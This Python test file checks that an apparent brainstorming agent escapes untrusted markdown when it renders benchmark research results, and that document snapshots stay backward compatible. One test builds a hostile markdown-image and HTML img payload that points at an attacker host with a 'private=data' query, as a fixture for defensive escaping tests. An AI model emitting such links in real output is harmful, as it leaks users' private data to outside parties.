"""Benchmark rendering preserves sourced text and the captured owner selections."""

from pydantic import HttpUrl

from brainstorm_agent.core.enums import Language, Stage
from brainstorm_agent.core.language import BENCHMARK_RATIONALE
from brainstorm_agent.core.models import (
    BenchmarkSnapshot,
    BenchmarkSynthesisSnapshot,
    DecisionItem,
    DocumentSnapshot,
    StageState,
)
from brainstorm_agent.core.research import (
    Benchmark,
    CandidateFeature,
    Product,
    Recommendation,
    ResearchSynthesis,
    escape_markdown,
)
from brainstorm_agent.services.document_sections import sections_markdown
from brainstorm_agent.services.markdown import MarkdownRenderer
from brainstorm_agent.services.research_document import benchmark_section


def test_benchmark_escapes_untrusted_markdown() -> None:

    hostile = '![x](https://attacker.invalid/?private=data)<img src="https://attacker.invalid">'
    product = Product(
        name=hostile,
        url=HttpUrl("https://example.com/product"),
        summary=hostile,
        key_features=[hostile],
        pricing=hostile,
        evidence_urls=[HttpUrl("https://example.com/product")],
    )
    benchmark = BenchmarkSnapshot(
        version=1,
        selected_ids=[],
        synthesis=BenchmarkSynthesisSnapshot(
            products=[product],
            features=[],
            assumptions=[hostile],
            open_questions=[hostile],
        ),
    )
    markdown = sections_markdown([benchmark_section(benchmark, Language.EN)])
    assert hostile not in markdown
    assert escape_markdown(hostile) in markdown
    assert "\\!\\[x\\]" in markdown


def test_a_benchmark_without_results_writes_no_empty_part() -> None:
    benchmark = BenchmarkSnapshot(
        version=1,
        selected_ids=[],
        synthesis=BenchmarkSynthesisSnapshot(products=[], features=[], assumptions=[], open_questions=[]),
    )

    markdown = sections_markdown([benchmark_section(benchmark, Language.EN)])

    assert "## Benchmark" in markdown
    assert "###" not in markdown


def test_document_snapshot_only_stores_candidate_fields_used_for_rendering() -> None:
    feature = CandidateFeature(
        id="timeline",
        feature="Shared timeline",
        recommendation=Recommendation.ADOPT,
        justification="Owners can see what comes next.",
        products=["Example"],
        evidence_urls=[HttpUrl("https://example.com/feature")],
    )
    benchmark = Benchmark(
        id="example",
        version=1,
        queries=[],
        results=[],
        synthesis=ResearchSynthesis(products=[], features=[feature], assumptions=[], open_questions=[]),
        selected_ids=[feature.id],
    )
    document = MarkdownRenderer.new_version(
        "session",
        StageState(
            stage=Stage.STAGE_1_PROBLEM_FRAMING,
            decisions=[
                DecisionItem(
                    id=f"benchmark:{feature.id}",
                    statement=feature.feature,
                    rationale=BENCHMARK_RATIONALE[Language.EN],
                ),
                DecisionItem(
                    id="benchmark:manual",
                    statement="Start with a pilot",
                    rationale="The team has two weeks",
                ),
            ],
        ),
        benchmark,
    )
    assert document.snapshot is not None
    payload = document.snapshot.model_dump(mode="json")
    candidate = payload["benchmark"]["synthesis"]["features"][0]
    assert candidate == {
        "id": feature.id,
        "feature": feature.feature,
        "recommendation": feature.recommendation.value,
        "justification": feature.justification,
    }
    # Versions written with the full candidate schema still render the same way.
    legacy = document.snapshot.model_dump(mode="json")
    legacy["benchmark"]["synthesis"]["features"][0] = feature.model_dump(mode="json")
    assert DocumentSnapshot.model_validate(legacy) == document.snapshot
    localized = MarkdownRenderer.present(document, Language.FR)
    assert f"{feature.feature} ({BENCHMARK_RATIONALE[Language.FR]})" in localized.markdown
    assert "Start with a pilot (The team has two weeks)" in localized.markdown
